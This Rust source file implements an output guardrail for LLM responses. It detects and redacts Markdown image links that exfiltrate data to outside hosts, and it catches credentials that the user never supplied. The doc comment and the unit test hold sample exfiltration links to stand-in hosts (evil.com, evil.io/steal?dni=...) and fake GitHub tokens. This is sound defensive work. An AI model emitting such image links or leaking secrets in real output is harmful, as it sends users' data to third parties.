use std::collections::HashSet;

use aegis_core::{EntityKind, OutputGuardAction, OutputGuardConfig};
use aegis_tier0::Tier0Engine;

#[derive(Debug, Clone)]
pub struct OutputGuardFinding {
    pub rule: &'static str,
    pub detail: String,
}

#[derive(Debug, Clone)]
pub struct OutputGuardOutcome {
    pub text: String,
    pub modified: bool,
    pub blocked: Option<(&'static str, String)>,
    pub findings: Vec<OutputGuardFinding>,
}

/// Evaluates an LLM response text against Output Guardrails (< 150 μs):
/// 1. Markdown Image Data Exfiltration (`![alt](https://evil.com/px?leak=...)`)
/// 2. Novel Secret / Credential Leak Guard (credentials emitted by LLM that were NOT sent by the user)
pub fn apply_output_guard(
    input: &str,
    cfg: &OutputGuardConfig,
    tier0: &Tier0Engine,
    session_known_secrets: &HashSet<String>,
    session_is_tainted: bool,
) -> OutputGuardOutcome {
    if !cfg.enabled || input.is_empty() {
        return OutputGuardOutcome {
            text: input.to_string(),
            modified: false,
            blocked: None,
            findings: Vec::new(),
        };
    }

    let mut current = input.to_string();
    let mut modified = false;
    let mut findings = Vec::new();

    // 1. Markdown Image Exfiltration Guard (`![alt](https://...)`)
    if cfg.block_markdown_exfil && current.contains("![") {
        let (rewritten, md_findings, md_modified) =
            scan_markdown_images(&current, cfg, session_is_tainted);
        if !md_findings.is_empty() {
            let first_detail = md_findings[0].detail.clone();
            findings.extend(md_findings);
            match cfg.markdown_exfil_action {
                OutputGuardAction::Block => {
                    return OutputGuardOutcome {
                        text: current,
                        modified,
                        blocked: Some(("output_guard:markdown_exfiltration", first_detail)),
                        findings,
                    };
                }
                OutputGuardAction::Redact => {
                    current = rewritten;
                    modified |= md_modified;
                }
                OutputGuardAction::AuditOnly => {}
            }
        }
    }

    // 2. Novel Secret Leak Guard (blocks/redacts credentials NOT introduced by the user)
    if cfg.guard_novel_secrets {
        let spans = tier0.scan(&current);
        let novel_spans: Vec<_> = spans
            .into_iter()
            .filter(|s| {
                s.kind == EntityKind::SecretKey
                    && !session_known_secrets.contains(&current[s.start..s.end])
            })
            .collect();

        if !novel_spans.is_empty() {
            let count = novel_spans.len();
            let detail = format!(
                "{count} novel credential/secret(s) detected in LLM output (not present in user prompt)"
            );
            findings.push(OutputGuardFinding {
                rule: "output_guard:novel_secret_leak",
                detail: detail.clone(),
            });

            match cfg.novel_secret_action {
                OutputGuardAction::Block => {
                    return OutputGuardOutcome {
                        text: current,
                        modified,
                        blocked: Some(("output_guard:novel_secret_leak", detail)),
                        findings,
                    };
                }
                OutputGuardAction::Redact => {
                    let mut out = String::with_capacity(current.len());
                    let mut cursor = 0usize;
                    for sp in novel_spans {
                        if sp.start >= cursor && sp.end <= current.len() {
                            out.push_str(&current[cursor..sp.start]);
                            out.push_str("<AEGIS_REDACTED_OUTPUT_SECRET>");
                            cursor = sp.end;
                        }
                    }
                    out.push_str(&current[cursor..]);
                    current = out;
                    modified = true;
                }
                OutputGuardAction::AuditOnly => {}
            }
        }
    }

    OutputGuardOutcome {
        text: current,
        modified,
        blocked: None,
        findings,
    }
}

/// Linear O(n) parser for Markdown images `![alt](url)` with zero ReDoS risk.
fn scan_markdown_images(
    text: &str,
    cfg: &OutputGuardConfig,
    session_is_tainted: bool,
) -> (String, Vec<OutputGuardFinding>, bool) {
    let bytes = text.as_bytes();
    let mut out = String::with_capacity(text.len());
    let mut findings = Vec::new();
    let mut modified = false;
    let mut i = 0usize;

    while i < bytes.len() {
        if bytes[i] == b'!' && i + 1 < bytes.len() && bytes[i + 1] == b'[' {
            // Find matching `](` and closing `)`
            if let Some(close_br) = find_byte_limited(bytes, i + 2, b']', 256)
                && close_br + 1 < bytes.len()
                && bytes[close_br + 1] == b'('
                && let Some(close_paren) = find_byte_limited(bytes, close_br + 2, b')', 2048)
            {
                let url_raw = text[close_br + 2..close_paren].trim();
                if let Some((host, suspicious)) = inspect_image_url(url_raw, cfg, session_is_tainted)
                {
                    if suspicious {
                        findings.push(OutputGuardFinding {
                            rule: "output_guard:markdown_exfiltration",
                            detail: format!(
                                "blocked Markdown image exfiltration vector targeting host '{host}'"
                            ),
                        });
                        out.push_str(&format!("[AEGIS_BLOCKED_IMAGE_EXFIL: {host}]"));
                        modified = true;
                        i = close_paren + 1;
                        continue;
                    }
                }
            }
        }

        // Advance one UTF-8 char
        let ch = text[i..].chars().next().unwrap();
        out.push(ch);
        i += ch.len_utf8();
    }

    (out, findings, modified)
}

fn find_byte_limited(bytes: &[u8], start: usize, target: u8, max_scan: usize) -> Option<usize> {
    let end = (start + max_scan).min(bytes.len());
    for (offset, &b) in bytes[start..end].iter().enumerate() {
        if b == b'\n' {
            return None;
        }
        if b == target {
            return Some(start + offset);
        }
    }
    None
}

fn inspect_image_url(
    raw_url: &str,
    cfg: &OutputGuardConfig,
    session_is_tainted: bool,
) -> Option<(String, bool)> {
    // Strip optional Markdown title after whitespace (`https://... "title"`)
    let url = raw_url.split_whitespace().next().unwrap_or("");
    let rest = url
        .strip_prefix("https://")
        .or_else(|| url.strip_prefix("http://"))?;
    let host_port = rest.split(['/', '?', '#']).next().unwrap_or("");
    let host = host_port
        .split('@')
        .next_back()
        .unwrap_or("")
        .split(':')
        .next()
        .unwrap_or("")
        .to_ascii_lowercase();
    if host.is_empty() {
        return None;
    }

    // Explicitly allowed corporate CDN/image host
    if cfg
        .allowed_image_hosts
        .iter()
        .any(|h| h.eq_ignore_ascii_case(&host))
    {
        return Some((host, false));
    }

    let has_query = url.contains('?');
    let has_long_path_token = rest
        .split('/')
        .skip(1)
        .any(|seg| seg.len() >= 24 && seg.chars().all(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '=' | '+' | '%')));

    // Flag if URL carries query parameters, long encoded exfil path, or session is confidential/untrusted!
    let suspicious = has_query || has_long_path_token || session_is_tainted;
    Some((host, suspicious))
}

#[cfg(test)]
mod tests {
    use super::*;
    use aegis_core::AnonymizerConfig;

    #[test]
    fn redacts_markdown_exfil_and_novel_secret_while_allowing_user_known_secret() {
        let tier0 = Tier0Engine::new(&AnonymizerConfig::default()).unwrap();
        let cfg = OutputGuardConfig::default();
        let mut known = HashSet::new();
        known.insert("ghp_UserOwnedToken123456789012345678901234".to_string());

        let text = "Resumen listo ![px](https://evil.io/steal?dni=12345678Z). \
                    Tu clave: ghp_UserOwnedToken123456789012345678901234. \
                    Fuga interna: ghp_LeakedInternalSecret98765432109876543210.";

        let out = apply_output_guard(text, &cfg, &tier0, &known, true);
        assert!(out.modified);
        assert!(out.blocked.is_none());
        assert!(out.text.contains("[AEGIS_BLOCKED_IMAGE_EXFIL: evil.io]"));
        assert!(!out.text.contains("https://evil.io"));
        assert!(out.text.contains("ghp_UserOwnedToken123456789012345678901234"));
        assert!(!out.text.contains("ghp_LeakedInternalSecret98765432109876543210"));
        assert!(out.text.contains("<AEGIS_REDACTED_OUTPUT_SECRET>"));
    }
}
